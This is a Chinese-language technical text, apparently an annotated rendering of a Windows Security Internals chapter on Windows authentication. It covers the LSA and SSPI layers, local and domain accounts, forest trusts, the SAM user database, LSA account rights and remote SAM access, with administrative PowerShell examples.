---
summary: 《Windows Security Internals》第3卷围绕本地安全机构（LSA）与 Windows 身份验证体系展开，介绍 SAM/SECURITY 数据库、LSA Secrets、SSPI/SSP、Active Directory 目录结构与安全描述符、交互式登录、NTLM 与中继、Kerberos 票据与委派，以及协商身份验证、凭据保护、审计和实验域搭建。
---

## 10. Windows 身份验证

Windows 的身份验证过程用于确认用户或其他安全主体的身份，并建立可供系统执行授权检查的安全上下文。在交互式登录等场景中，操作系统会根据认证结果建立登录会话和访问令牌，令牌随后用于标识进程或线程所代表的安全主体。

Windows 身份验证涉及多个层次。本章及下一章介绍身份验证基础、账户与安全策略的本地存储，以及如何读取这些配置。之后将讨论交互式身份验证，即用户直接使用 Windows 桌面等交互环境时的认证过程。最后几章讨论网络身份验证：远程客户端通过网络向服务证明身份，使服务能够依据相应安全上下文执行授权检查。例如，通过 SMB 访问文件共享时，服务器需要确定远程请求所代表的安全主体。

本章先介绍本地与域身份验证之间的关系，再讨论本地账户及安全配置如何保存，以及如何通过 PowerShell 检查这些配置。后续还会介绍 Windows 本地账户数据库的内部组织与密码验证信息的存储方式。

为了运行本书有关域身份验证的实验，可以按照附录 A 建立独立的域网络虚拟机环境。许多本地示例不依赖域，但需要域控制器或域账户的命令必须在相应的实验环境中执行。实际输出会随操作系统版本、账户及虚拟机配置变化，阅读时应重点理解其所体现的机制。

### 补充原理：Windows 身份验证体系的分层

阅读本卷时，容易遇到多个名称相近的组件：LSA、LSASS、Authentication Package、SSP、SSPI，以及负责最终访问检查的 SRM。它们属于同一安全体系中的不同层次，并不是几个名称不同但功能相同的服务。

![Windows 身份验证体系：登录与网络安全上下文](./image/diagrams/windows-authentication-architecture.svg)

*补充示意图：本地登录接口和网络安全接口具有不同入口，可利用共同的身份验证组件和安全策略。应用安全上下文与内核令牌并非同一种对象；图示为职责关系，不表示所有调用都必须经过同一条内部函数路径。*

| 名称 | 所在层次与职责 |
| --- | --- |
| LSASS（Local Security Authority Subsystem Service） | Windows 系统进程，承载 LSA 相关服务及安全组件 |
| LSA（Local Security Authority） | 本地安全机构，管理身份验证、登录会话及本地安全策略等职责 |
| Authentication Package（AP） | 处理 LSA 登录认证数据，返回建立登录会话及令牌所需的身份信息 |
| SSP（Security Support Provider） | 提供网络身份验证、安全上下文、完整性或机密性等安全服务 |
| SSP/AP | 同时实现 SSP 与身份验证包接口的安全包 |
| SSPI（Security Support Provider Interface） | 应用使用安全包的统一接口，不是网络身份验证协议 |
| SRM（Security Reference Monitor） | 内核安全机制的一部分，执行对象访问检查等安全操作 |

理解这些层次时，应从应用所要完成的任务出发。Winlogon 希望为已经证明身份的用户建立本地登录环境，因此会进入 LSA 的登录认证路径。SMB 客户端或 HTTP 应用则需要与远程服务建立安全上下文，通常通过 SSPI 调用适用的安全包。二者可能使用同一个 Kerberos 实现，但接口和返回结果的含义不同。

安全包需要适用的认证依据。对于本地账户，该依据通常来自本机 SAM；对于域账户，可能需要域控制器的 KDC 或其他相应认证服务；本地登录权限等策略还需在目标系统处理。LSA 不能仅凭账户名决定访问权，域控制器也不是每一次本地文件访问的直接裁决者。

例如 Alice 完成域登录后，可以在自己的桌面环境启动进程；进程通过访问令牌表达当前安全主体。随后她访问文件服务器时，应用借助 SSPI 和 Kerberos 建立远端安全上下文，文件服务器据此处理身份信息，并使用适用的有效令牌进行资源访问检查。客户端的本地内核令牌并没有作为网络数据原样传递到服务器。

服务端的 SSPI 安全上下文也不会自动变成访问令牌。如果服务需要以客户端身份访问本地资源，通常必须显式调用 `ImpersonateSecurityContext` 开始模拟，并在操作完成后调用 `RevertSecurityContext` 恢复原身份；服务也可以在适用场景中通过 `QuerySecurityContextToken` 获取与安全上下文关联的令牌句柄。是否执行模拟由服务的代码和安全策略决定，不能假设每次 `AcceptSecurityContext` 成功后，服务的所有代码都会自动以客户端身份运行。

参考：[Windows Authentication Architecture](https://learn.microsoft.com/en-us/windows-server/security/windows-authentication/windows-authentication-architecture)、[LSA Authentication Model](https://learn.microsoft.com/en-us/windows/win32/secauthn/lsa-authentication-model)、[SSP/AP](https://learn.microsoft.com/en-us/windows/win32/secauthn/security-support-provider-authentication-packages)、[SSPI Architecture](https://learn.microsoft.com/en-us/windows-server/security/windows-authentication/security-support-provider-interface-architecture)。

### 域身份验证

Windows 可以使用本地账户数据库，也可以使用 AD 域提供的集中身份管理服务。账户与组的身份信息、安全凭据以及相关策略由对应的安全管理机构维护。身份验证回答主体是谁，授权检查则依据主体的安全上下文和资源权限决定能够执行哪些操作。在讨论具体配置之前，需要先区分独立计算机与企业域的账户模型。

![Windows 身份验证与授权的区别](./image/diagrams/authentication-authorization.svg)

*补充示意图：本地登录建立登录会话与访问令牌；网络服务通过 SSPI 建立协议安全上下文，只有在适用的模拟或令牌查询路径中才会使用相应的客户端令牌。*

#### 本地身份验证

独立 Windows 计算机具有自己的本地账户命名空间，如图 10-1 所示。本书将这一命名空间称为本地域，以便与 AD 域进行对照。

![img](./image/03.PART%20III%20THE%20LOCAL%20SECURITY%20AUTHORITY%20AND%20AUTHENTICATION/Figure10-1.webp)

图 10-1：独立计算机上的本地域

本地账户和组由当前计算机的安全账户管理器维护，其身份作用范围与该计算机有关。本地安全策略控制这台计算机的账户权限和安全配置。本地账户也可以在网络服务允许的情况下由远程客户端使用，并不意味着其只能进行物理控制台登录。图 10-1 中的计算机名为 *GRAPHITE*；该名称也可以用于限定本地账户的名称。

#### 企业网络域

图 10-2 展示了下一级别的复杂性，即企业网络域。

![img](./image/03.PART%20III%20THE%20LOCAL%20SECURITY%20AUTHORITY%20AND%20AUTHENTICATION/Figure10-2.webp)

图 10-2：单一企业网络域

企业 AD 域将域用户、组和计算机账户等目录信息集中维护在域控制器上，域成员仍然可以拥有自己的本地账户。用户进行域身份验证时，Windows 根据登录方式及认证协议与相应的认证机构交互，例如通过 Kerberos 与域控制器上的 KDC 通信。断网时的缓存域登录属于另一种情形。第 12 章和第 14 章将分别介绍交互式身份验证及 Kerberos 的具体机制。

一个域可以部署多台域控制器，它们利用 AD 复制机制同步目录数据。由于复制需要时间，各 DC 的数据不一定在每个瞬间完全一致。部署多台可用 DC 有助于避免单台服务器故障导致域服务中断，但实际可用性还取决于网络连接、站点配置及复制健康状况。

域成员可以根据组策略（Group Policy）自动应用集中定义的用户及计算机配置。GPO 的目录部分和文件部分由相应的 AD 与 SYSVOL 复制机制维护，客户端按照组策略处理规则应用适用设置。域成员计算机还具有独立的计算机账户，使计算机能够以自身身份访问域服务，例如在没有交互式用户登录的情况下获取计算机策略。

AD 域使用 DNS 域名，例如图 10-2 中的 *mineral.local*。为了兼容传统 Windows 名称格式及应用程序，每个域还具有 NetBIOS 域名，例如 *MINERAL*。这两个名称可以分别用于不同的名称表示方式。*mineral.local* 在本书中作为实验示例；生产环境通常应使用自己拥有的已注册 DNS 域名或其子域，避免将 *.local* 用作真实 AD DNS 命名空间时与 mDNS 等本地名称解析机制发生冲突。

加入 AD 域并不会取消域成员计算机自身的本地账户命名空间。只要账户状态和登录策略允许，用户仍可以使用目标计算机的本地账户进行身份验证。本地账户也可以用于访问该计算机所提供的远程服务，但其身份不会因为计算机加入域而自动成为域账户，也不会自动获得其他计算机上资源的访问权限。

本地组还决定了域用户进行身份验证时获得的访问权限。例如，如果域用户位于本地 *Administrators* 组中，那么他们将成为本地计算机的管理员。但是，该访问权限不会扩展到该计算机之外。用户在一台计算机上是本地管理员，并不意味着他们会在网络上的另一台计算机上获得管理员访问权限。

#### 本地账户、域账户与缓存登录的区别

本地账户与域账户的差别不只是用户名格式不同，关键在于**哪个安全机构负责验证凭据**。下面列出三种常见路径：

| 登录场景 | 主要认证依据 | 典型认证路径 |
| --- | --- | --- |
| 本地账户在线登录 | 当前计算机的 SAM | LSA 登录接口 → MSV1_0 → 本地 SAM |
| 域账户在线登录 | AD DS 中的域账户 | LSA 登录接口 → Kerberos 身份验证包 → 域控制器 KDC |
| 域账户离线交互式登录 | 本机 SECURITY hive 中的缓存验证器 | LSA 登录接口 → MSV1_0 → 本地缓存验证 |

![本地账户、域账户与缓存登录路径](./image/diagrams/local-domain-authentication.svg)

*补充示意图：域账户在线登录通常由 Kerberos/KDC 验证；当域控制器不可达时，受支持的交互式登录可以使用本机缓存验证器。图示为典型路径，不代表所有登录类型都只使用一种认证包。*

MSV1_0 不只用于本地账户。它也可以通过 Netlogon 与域控制器配合执行 NTLM 传递身份验证。反过来，域账户的离线缓存登录也不意味着客户端能够用缓存验证器向其他计算机进行网络身份验证：缓存验证器只用于本机验证离线交互式登录，不能作为可直接传递给远程服务器的 NTLM 凭据。

#### 域林

下一层级的复杂性是*域林*。在此上下文中，*林*指的是一组相关域的集合。这些域可能共享共同的配置或组织结构。在图10-3中，三个域构成了该林：*mineral.local*，作为林的根域，以及两个子域，*engineering.mineral.local*和*sales.mineral.local*。每个域维护自己的用户、计算机和组策略。

![img](./image/03.PART%20III%20THE%20LOCAL%20SECURITY%20AUTHORITY%20AND%20AUTHENTICATION/Figure10-3.webp)

图10-3：域林

林中一项重要的安全机制是信任关系（Trust Relationship）。域间信任允许一个域在适用的信任规则下接受另一个域所认证的主体。信任可以是单向的，也可以是双向的。图 10-3 中，林根域与 engineering.mineral.local、sales.mineral.local 之间均存在双向信任。新建子域时，父子域之间默认建立双向、可传递的信任关系。这为双方用户进行跨域身份验证提供条件，但并不自动向用户授予对另一域中资源的访问权限。

engineering.mineral.local 与 sales.mineral.local 不需要为彼此建立额外的直接信任，就可以通过共同父域形成可传递的认证路径。双方用户可以在满足适用条件时向另一域的服务认证；最终资源访问仍取决于目标侧的授权规则。第 14 章将介绍 Kerberos 如何沿信任路径处理引用票据。

林提供全局编录（Global Catalog，GC）功能。承担 GC 角色的域控制器保存本域的完整目录副本，以及其他域对象的部分属性副本，因此能够支持林范围的目录查询，而无需客户端逐个查询所有域。全局编录并非独立于域控制器的单一中央数据库。

不同林可以通过适用的信任建立跨边界认证关系，如图 10-4 所示。它们仍是独立的林，并不会因建立信任而合并目录、架构或账户数据库。管理员可以在林根域之间建立林信任，或在不同林的特定域之间建立外部信任，并选择所需方向。

![img](./image/03.PART%20III%20THE%20LOCAL%20SECURITY%20AUTHORITY%20AND%20AUTHENTICATION/Figure10-4.webp)

图10-4：具有信任关系的多个林

应当区分林信任与外部信任。林信任可以在建立信任的两个林之间支持适用的传递认证路径，但不会自动将信任扩展至第三个林；外部信任通常是两个特定域之间的非传递信任。因此，图 10-4 中 vegetable.local 与 mineral.local 的信任并不意味着 vegetable.local 自动接受其他林中的所有身份，即使那些林与 mineral.local 存在另外的信任关系。

> 注意
>
> *管理信任关系可能很复杂，尤其是当域和林的数量增长时。可能会无意中创建信任关系，恶意用户可利用这些关系来危害企业网络。我不会讨论如何分析这些关系以发现安全问题；但是，安全工具BloodHound (*https://github.com/SpecterOps/BloodHound*) 可以帮助解决此问题。*

接下来的几章将重点介绍本地域和简单林的配置。如果您想了解更复杂的域关系，Microsoft技术文档是一个很好的资源。现在，让我们继续详细说明本地域如何存储身份验证配置。

### 本地域配置

在Windows系统为用户创建令牌对象之前，用户必须先进行身份验证；而要向系统验证身份，用户必须提供身份证明。这可能是用户名和密码、智能卡或生物特征（如指纹）等形式。

系统需要安全维护身份验证所需的账户信息、验证材料及安全策略。这些材料并不都以用户原始凭据的形式保存。本地安全机构（Local Security Authority，LSA）是 Windows 的安全子系统，其用户态服务主要由 LSASS 进程承载，并与相应的安全包及账户管理组件协作。图 10-5 概述了本地账户与安全策略的存储关系。

![img](./image/03.PART%20III%20THE%20LOCAL%20SECURITY%20AUTHORITY%20AND%20AUTHENTICATION/Figure10-5.webp)

图10-5：本地域配置数据库

Windows 为本地账户管理和 LSA 安全策略管理提供相应接口，PowerShell 等应用可以利用这些接口查询或修改获准访问的数据。账户数据库与 LSA 策略数据库承担不同职责：前者提供本地账户及组信息，后者管理本地安全策略及相关对象。不能因为两类接口都由安全子系统提供，就将它们视为同一数据库。

#### 用户数据库

本地用户数据库维护两类主要账户信息：本地用户的账户名、SID、账户属性及密码验证材料；以及本地组的名称、SID 和成员关系。密码验证材料不应理解为可直接读取的明文密码。下文分别介绍这些信息。

##### 检查本地用户账户

您可以使用PowerShell内置的Get-LocalUser命令检查本地用户账户（代码清单 10-1）。


```
PS> Get-LocalUser | Select-Object Name, Enabled, Sid
Name               Enabled SID
----               ------- ---
admin              True    S-1-5-21-2318445812-3516008893-216915059-1001
Administrator      False   S-1-5-21-2318445812-3516008893-216915059-500
DefaultAccount     False   S-1-5-21-2318445812-3516008893-216915059-503
Guest              False   S-1-5-21-2318445812-3516008893-216915059-501
user               True    S-1-5-21-2318445812-3516008893-216915059-1002
WDAGUtilityAccount False   S-1-5-21-2318445812-3516008893-216915059-504
```


*代码清单 10-1：使用Get-LocalUser命令显示本地用户账户*

此命令列出设备上所有本地用户的名称和SID，并指示每个用户是否已启用。如果用户未启用，LSA将不允许该用户进行身份验证，即使他们提供了正确的密码。

您会注意到所有SID都有一个共同的前缀；只有最后的RID不同。这个共同前缀是*机器SID*，它在Windows安装时随机生成。由于是随机生成的，每台机器都应有唯一的机器SID。您可以使用Get-NtSid并指定本地计算机的名称来获取机器SID，如代码清单 10-2所示。


```
PS> Get-NtSid -Name $env:COMPUTERNAME
Name      Sid
----      ---
GRAPHITE\ S-1-5-21-2318445812-3516008893-216915059
```


*代码清单 10-2：查询机器SID*

没有公共 API 可以直接读取本地用户的明文密码。Windows 保存的是密码验证材料，而不是原始密码。常见的 NT 哈希（NT OWF）是对密码的 UTF-16LE 字节执行 MD4 得到的 16 字节结果；在 SAM 中，它还会受到额外加密保护，并非以可直接读取的明文哈希保存。

本地交互式登录时，LSA 通过 `LsaLogonUser` 调用相应的身份验证包。典型情况下，`MSV1_0` 会根据用户名查询本地 SAM 中的账户记录，并验证提交的凭据。**不要把这一过程概括成“LSA 自己读取 SAM 并比较字符串”**：LSA 负责协调登录认证，具体验证由身份验证包及账户数据库协作完成。

NT 哈希仍然是重要的安全材料，因为弱密码可能被离线猜测；在 NTLM 身份验证中，它还可以作为挑战响应计算所需的密钥材料，这也是 *Pass-the-Hash* 技术成立的基础。但这不意味着 NT 哈希是适用于所有远程协议的通用密码：Kerberos 有自己的票据和密钥流程，具体认证路径取决于服务、协议和策略。

> **历史兼容性：** LM 哈希属于旧式兼容机制，现代 Windows 默认不再存储它。学习当前 Windows 身份验证时，理解 NT 哈希及其保护方式即可，不必深入记忆 LM 哈希的生成算法。

您可以使用New-LocalUser命令创建新的本地用户，如代码清单 10-3所示。您需要为用户提供用户名和密码，并且通常需要本地 Administrators 成员身份或相应的委派权限才能创建账户。**创建用户本身不会自动赋予管理员权限**；用户之后能够执行哪些操作，取决于其组成员关系、登录权利分配和目标资源的访问控制规则。




```
❶ PS> $password = Read-Host -AsSecureString -Prompt "Password"
Password: ********

PS> $name = "Test"
❷ PS> New-LocalUser -Name $name -Password $password -Description "Test User"
Name Enabled Description
---- ------- -----------
Test True    Test User

❸ PS> Get-NtSid -Name "$env:COMPUTERNAME\$name"
Name          Sid
----          ---
GRAPHITE\Test S-1-5-21-2318445812-3516008893-216915059-1003
```


*代码清单 10-3：创建新的本地用户*

要创建新的本地用户，首先我们必须获取用户的密码❶。此密码必须是安全字符串，因此我们将 `AsSecureString` 参数传递给 `Read-Host` 命令。然后我们使用 `New-LocalUser` 命令创建用户，向其传递用户名和安全密码❷。执行该命令通常需要本地 Administrators 成员身份或相应的委派权限。如果未返回错误，则创建成功。**创建账户本身不会赋予管理员权限**；新用户的实际权限由组成员关系、登录权利分配和目标资源的访问控制决定。

创建用户后，我们可以查询LSA为新用户分配的SID。为此，我们使用`Get-NtSid`命令，并传入用户的完整名称，包括本地计算机名❸。您会注意到，该SID由机器SID和递增的最终RID组成。在此例中，下一个RID是1003，但根据本地创建的其他用户或组，它可能是任何值。

#### SecureString 的用途与局限

`Read-Host -AsSecureString` 返回 `System.Security.SecureString`，因为 `New-LocalUser -Password` 等 PowerShell 命令接受这种类型。它可以缩短敏感文本以明文形式暴露在托管内存中的时间，并在 Windows 平台上利用底层保护机制保存内容。

但 `SecureString` 不是密码保险库，也不是抵御本机管理员、进程内恶意代码或内存转储的安全边界。调用需要明文的本机 API 时，内容仍然必须在某个时刻转换为可使用的形式。Microsoft 当前文档也不建议在新的 .NET 开发中依赖 `SecureString` 作为通用秘密存储方案。

在本例中使用它，是因为 PowerShell 本地账户管理命令需要 `SecureString` 参数；不要据此认为密码在整个认证流程中都不会以明文形式出现。对于长期保存的凭据，应使用受支持的凭据管理或秘密存储机制，而不是把 `SecureString` 当成独立的密钥库。

要从本地系统删除在代码清单 10-3中创建的用户，请使用`Remove-LocalUser`命令：

```
PS> Remove-LocalUser -Name $name
```

请注意，此命令仅删除账户；删除操作并不保证用户可能创建的任何资源都会被移除。因此，LSA不应重用RID：这可能会允许新用户访问先前已删除用户账户的资源。

##### 检查本地组

您可以通过使用`Get-LocalGroup`命令，以类似于检查用户的方式检查本地组（代码清单 10-4）。

```
PS> Get-LocalGroup | Select-Object Name, Sid
Name                    SID
----                    ---
Awesome Users           S-1-5-21-2318445812-3516008893-216915059-1002
Administrators          S-1-5-32-544
Backup Operators        S-1-5-32-551
Cryptographic Operators S-1-5-32-569
--snip--
```

*代码清单 10-4：使用`Get-LocalGroup`命令显示本地组*

您会注意到列表中有两种类型的SID。第一组*Awesome Users*的SID以机器SID为前缀。这是一个本地定义的组。其余组的SID具有不同的前缀。正如我们在第5章中所见，这是*BUILTIN*域的域SID。这些组，如*BUILTIN\Administrators*，是随用户数据库默认创建的。

用户数据库中的每个本地组都有一个成员列表，成员可以是用户或其他组。我们可以使用`Get-LocalGroupMember`命令获取组成员列表，如代码清单 10-5所示。

```
PS> Get-LocalGroupMember -Name "Awesome Users"
ObjectClass Name                     PrincipalSource
----------- ----                     ---------------
User        GRAPHITE\admin           Local
Group       NT AUTHORITY\INTERACTIVE Unknown
```

*代码清单 10-5：显示* Awesome Users *组的本地组成员*

代码清单 10-5为*Awesome Users*组的每个成员显示了三列。ObjectClass列表示条目的类型（在此例中为User或Group）。如果添加了一个组作为条目，则该组的所有成员也将是外层组的成员。因此，此输出表明*INTERACTIVE*组的所有成员也是*Awesome Users*组的成员。

代码清单 10-6展示了如何使用`New-LocalGroup`和`Add-LocalGroupMember`命令添加新组和新组成员。您需要以管理员身份运行这些命令。

```
PS> $name = "TestGroup"
❶ PS> New-LocalGroup -Name $name -Description "Test Group"
Name      Description
----      -----------
TestGroup Test Group

❷ PS> Get-NtSid -Name "$env:COMPUTERNAME\$name"
Name               Sid
----               ---
GRAPHITE\TestGroup S-1-5-21-2318445812-3516008893-216915059-1005

❸ PS> Add-LocalGroupMember -Name $name -Member "$env:USERDOMAIN\$env:USERNAME"
PS> Get-LocalGroupMember -Name $name
ObjectClass Name           PrincipalSource
----------- ----           ---------------
❹ User        GRAPHITE\admin Local
```

*代码清单 10-6：添加新的本地组和组成员*

我们首先添加一个新的本地组，指定组的名称❶。与用户一样，我们可以使用`Get-NtSid`命令查询组的SID❷。

要向组中添加新成员，我们使用`Add-LocalGroupMember`命令，指定组和要添加的成员❸。查询组成员身份显示用户已成功添加❹。请注意，该用户在下一次成功进行身份验证之前，不会获得额外组的访问权限；也就是说，该组不会自动添加到该用户的现有令牌中。

要删除在代码清单 10-6中添加的本地组，请使用`Remove-LocalGroup`命令：


```
PS> Remove-LocalGroup -Name $name
```


关于用户数据库，我们就说到这里。接下来，让我们转向LSA维护的另一个数据库：策略数据库。

#### LSA 策略数据库

本地安全机构（Local Security Authority，LSA）还维护与本地安全策略相关的数据库，其中包括账户权利分配、系统审计策略以及供系统服务和凭据管理使用的机密对象（LSA Secret）。本节先讨论账户权利，后文介绍 LSA 策略数据库的访问机制。

Windows 的用户权利分配（User Rights Assignment）包含两类需要区分的配置：账户登录权利（Account Right / Logon Right）用于决定账户是否可以采用某种登录类型；系统特权（Privilege）则规定安全主体可以执行哪些特定系统操作。LSA 相关管理接口可以配置这两类权利，但它们在登录与访问检查中发挥不同作用。分配对象可以是用户或组的 SID。代码清单 10-7 使用 `Get-NtAccountRight` 查看相关分配。




```
PS> Get-NtAccountRight -Type Privilege
Name                          Sids
----                          ----
SeCreateTokenPrivilege
SeAssignPrimaryTokenPrivilege NT AUTHORITY\NETWORK SERVICE, ...
SeLockMemoryPrivilege
SeIncreaseQuotaPrivilege      BUILTIN\Administrators, ...
SeMachineAccountPrivilege
SeTcbPrivilege
SeSecurityPrivilege           BUILTIN\Administrators
SeTakeOwnershipPrivilege      BUILTIN\Administrators
--snip--
```


*代码清单 10-7：显示本地系统的特权账户权限*

本例通过 `Type` 参数仅枚举特权类账户权利。输出包含各特权名称及获分配该权利的用户或组 SID。能够读取哪些信息取决于调用者对本地安全策略的访问权限；示例在具有相应管理权限的环境下执行。

这里显示的是**账户权利分配策略**，不是某个用户当前访问令牌中的特权清单。策略指定哪些用户或组在登录时有资格获得相应特权；登录时，LSA 根据用户及其组的 SID 构造令牌，并可能受到登录类型、UAC、受限令牌和其他策略影响。即使某项特权已分配给账户，它也可能没有出现在当前令牌中，或在令牌中处于禁用状态。要检查实际令牌，应使用第 4 章介绍的 `Get-NtTokenPrivilege`，并分别确认特权是否存在及是否启用。

您会注意到其中一些条目是空的。然而，这并不一定意味着没有用户或组被分配此特权；例如，当创建*SYSTEM*用户令牌时，诸如`SeTcbPrivilege`之类的特权会自动分配，而无需参考账户权限分配。

> 注意
>
> *如果将高风险特权（例如 `SeTcbPrivilege`，即 Act as part of the operating system）分配给普通账户，可能使该账户获得远超普通用户的安全能力。它并不意味着账户在组成员关系上自动成为 Administrators，但由于该特权可影响令牌和安全上下文创建，应将其视为极高风险的系统级授权。第 12 章会介绍它在令牌创建中的作用。*

我们可以使用相同的`Get-NtAccountRight`命令，但使用不同的`Type`值来列出登录账户权限。请以管理员身份运行代码清单 10-8中的命令。


```
PS> Get-NtAccountRight -Type Logon
Name                              Sids
----                              ----
SeInteractiveLogonRight           BUILTIN\Backup Operators, BUILTIN\Users, ...
SeNetworkLogonRight               BUILTIN\Backup Operators, BUILTIN\Users, ...
SeBatchLogonRight                 BUILTIN\Administrators, ...
SeServiceLogonRight               NT SERVICE\ALL SERVICES, ...
SeRemoteInteractiveLogonRight     BUILTIN\Remote Desktop Users, ...
SeDenyInteractiveLogonRight       GRAPHITE\Guest
SeDenyNetworkLogonRight           GRAPHITE\Guest
SeDenyBatchLogonRight
SeDenyServiceLogonRight
SeDenyRemoteInteractiveLogonRight
```


*代码清单 10-8：显示本地系统的登录账户权限*

表中名称与系统特权的命名方式相似，但这里列举的是登录权利。它们限制特定登录类型，而不是令牌的 TokenPrivileges 列表。常见登录权利具有对应的允许和拒绝形式，详见表 10-1。

| 允许权限                     | 拒绝权限                          | 描述                                                         |
| :--------------------------- | :-------------------------------- | :----------------------------------------------------------- |
| SeInteractiveLogonRight      | SeDenyInteractiveLogonRight       | 进行交互式会话的身份验证。                                   |
| SeNetworkLogonRight          | SeDenyNetworkLogonRight           | 从网络进行身份验证。                                         |
| SeBatchLogonRight            | SeDenyBatchLogonRight             | 在没有交互式控制台会话的情况下对本地系统进行身份验证。       |
| SeServiceLogonRight          | SeDenyServiceLogonRight           | 对服务进程进行身份验证。                                     |
| SeRemoteInteractiveLogonRight | SeDenyRemoteInteractiveLogonRight | 进行身份验证以与远程桌面交互。                               |

对于受相应登录权利约束的登录类型，系统需要考虑账户自身及其组成员资格带来的允许与拒绝分配。凭据正确不代表登录必然成功：缺少适用的允许权利，或者存在相应拒绝权利，都可能导致登录失败。例如本地交互式登录受 SeInteractiveLogonRight 及对应拒绝权利约束；网络登录使用不同的登录权利。对应的显式拒绝权利优先于允许权利。但即使网络登录成功，访问某个文件共享还需要满足共享及文件系统等资源授权条件。

PowerShell模块还提供了修改用户权限分配的命令。您可以使用`Add-NtAccountRight`命令向账户权限中添加SID。要移除SID，请使用`Remove-NtAccountRight`命令。我们将在第12章中看到如何使用这些命令的示例。

##### 补充原理：账户信息、登录权利与资源权限的来源

Windows 不存在一张可以完整描述某个用户所有访问权限的单一账户权限表。账户数据库提供身份与组关系，本机安全策略规定登录条件及特权分配，资源本身的安全描述符定义适用的对象访问规则。这些数据在不同时间由不同组件使用。

![账户信息、安全策略与令牌构造的关系](./image/diagrams/account-policy-token-authorization.svg)

*补充示意图：身份数据与本机安全策略在登录及令牌构造过程中汇合；资源的安全描述符和访问掩码在实际访问时另行参与授权。图为逻辑关系，不代表固定的内部调用顺序。*

| 层次 | 主要内容 | 解决的问题 |
| --- | --- | --- |
| 本机 SAM 或 AD DS | 账户身份、SID、组关系、认证所需的验证材料 | 主体身份从何处确认 |
| 本机 LSA Policy | 登录权利、系统特权分配及其他本地安全策略 | 主体可采用何种登录类型、可获得哪些系统能力 |
| Access Token | 当前安全上下文的用户、组、特权及其他属性 | 此次访问由谁代表、使用哪些有效安全属性 |
| Security Descriptor | 所有者、DACL、SACL 及相关控制信息 | 资源自身采用哪些保护规则 |
| Desired Access | 本次请求所需的访问掩码 | 本次访问具体需要哪些操作权限 |

以域用户 Alice 为例。账户 SID 及适用的域组信息由域身份体系提供；FILE01 还可以通过本地组与本地安全策略为该身份建立相应的访问上下文。即使 Alice 在域中的账户与组关系没有变化，FILE01 和 FILE02 的登录条件、特权分配和资源 ACL 也可能不同。

登录权利、特权及访问权限虽然都与“权限”有关，却具有不同的判断对象：

- 登录权利用于判断是否允许相应登录操作。例如允许网络登录，不表示自动允许读取某个共享文件。
- 系统特权用于规定特定系统操作的资格。策略中已分配某项特权，不表示当前每个令牌都包含并启用了该特权。
- 对象访问权限描述对某个对象的具体操作，例如读取文件数据或修改注册表值。通常由访问令牌、资源的保护规则及本次访问要求共同决定。

组策略更新用户权利分配后，新的设置通常在随后的适用登录和令牌创建过程中体现。已经创建的令牌不是本地策略数据库的实时视图。排查某个用户为何无法执行操作时，应区分策略中的分配、当前令牌的实际属性和目标对象的保护规则，而不是只检查账户所属组。

参考：[Account Rights Constants](https://learn.microsoft.com/en-us/windows/win32/secauthz/account-rights-constants)、[Privileges](https://learn.microsoft.com/en-us/windows/win32/secauthz/privileges)、[Assigning Privileges to an Account](https://learn.microsoft.com/en-us/windows/win32/secbp/assigning-privileges-to-an-account)、[Access Rights and Access Masks](https://learn.microsoft.com/en-us/windows/win32/secauthz/access-rights-and-access-masks)。

### 远程 LSA 服务

前面使用 `Get-LocalUser` 和 `Get-NtAccountRight` 等 PowerShell 命令查看了本地账户和安全策略配置。这些命令通过高级 API 与系统交互，但底层并不只是简单读取数据库文件。图 10-6 展示了 Windows 如何向应用程序提供访问 SAM 和 LSA 策略信息的接口。

![img](./image/03.PART%20III%20THE%20LOCAL%20SECURITY%20AUTHORITY%20AND%20AUTHENTICATION/Figure10-6.webp)

图 10-6：LSA 的远程服务和对象

以 `Get-LocalUser` 为例，它通过 Windows 提供的账户管理接口枚举本地用户。账户记录由安全账户管理器（Security Account Manager，SAM）维护，底层可通过 SAM 远程协议所定义的对象及操作访问。客户端需要取得适用的服务器和域对象访问权限，才能枚举用户、组或别名等目录对象。具体可执行的操作受到对应句柄权限的限制。

另一方面，LSA 策略信息保存在系统的 SECURITY 注册表配置单元中，并可通过本地安全机构提供的策略接口访问。对于远程操作，Windows 定义了 LSA 远程协议，用于管理或查询受支持的策略对象。

SAM 远程协议与 LSA 远程协议分别管理不同类别的安全信息，但具有类似的对象访问模型：

- 客户端先建立与目标服务的连接，并打开相应的服务器或策略对象。
- 在取得必要的访问权限后，再打开或查询域、用户、账户权利等具体对象。
- 服务依据相关对象的安全描述符和访问掩码判断是否允许操作。

高级 PowerShell 命令可以在本机调用相关接口，而支持远程访问的协议也可用于经过授权的远程管理。为了理解其对象模型和权限检查行为，后续章节将通过底层 API 解释如何访问相应的账户及策略对象。

#### SAM 远程服务

Microsoft 在 *MS-SAMR* 文档中记录了用于访问 SAM 的服务，该文档可在线获取。幸运的是，我们不需要自己重新实现这个协议。我们可以使用 `SamConnect` Win32 API 建立到 SAM 的连接，该 API 返回一个句柄，供后续请求使用。

在 代码清单 10-9 中，我们使用 `Connect-SamServer` 命令建立到 SAM 的连接，该命令封装了 `SamConnect` API。

```
PS> $server = Connect-SamServer -ServerName 'localhost'
PS> Format-NtSecurityDescriptor $server -Summary -MapGeneric
<Owner> : BUILTIN\Administrators
<Group> : BUILTIN\Administrators
<DACL>
Everyone: (Allowed)(None)(Connect|EnumerateDomains|LookupDomain|ReadControl)
BUILTIN\Administrators: (Allowed)(None)(Full Access)
NAMED CAPABILITIES\User Signin Support: (Allowed)(None)(GenericExecute|GenericRead)
```


*代码清单 10-9：连接到 SAM 并显示其安全描述符*

您可以使用 `ServerName` 属性指定包含 SAM 的服务器名称。在本例中，我们使用 *localhost*（为了清晰起见；指定此值是多余的，因为它是该命令的默认值）。该连接具有关联的安全描述符，我们使用 第 5 章 中介绍的 `Format-NtSecurityDescriptor` 命令进行查询。

> 注意
>
> *在 第 6 章 中，我们讨论了使用 `Set-NtSecurityDescriptor` 命令修改安全描述符。您可以使用它来授予其他用户对 SAM 的访问权限，但不建议这样做；如果操作不当，可能会授予低权限用户 SAM 访问权限，从而导致权限提升，甚至远程入侵 Windows 系统。*

您可以使用 `Access` 参数在连接上请求特定的访问权限。如果未指定（如 代码清单 10-9 中的情况），该命令将请求最大允许的访问权限。以下是 SAM 服务器连接定义的访问权限：

Connect  允许连接到 SAM 服务器

Shutdown  允许关闭 SAM 服务器

Initialize  允许初始化 SAM 数据库

CreateDomain  允许在 SAM 数据库中创建新域

EnumerateDomains  允许枚举 SAM 数据库中的域

LookupDomain  允许从 SAM 数据库中查找域信息

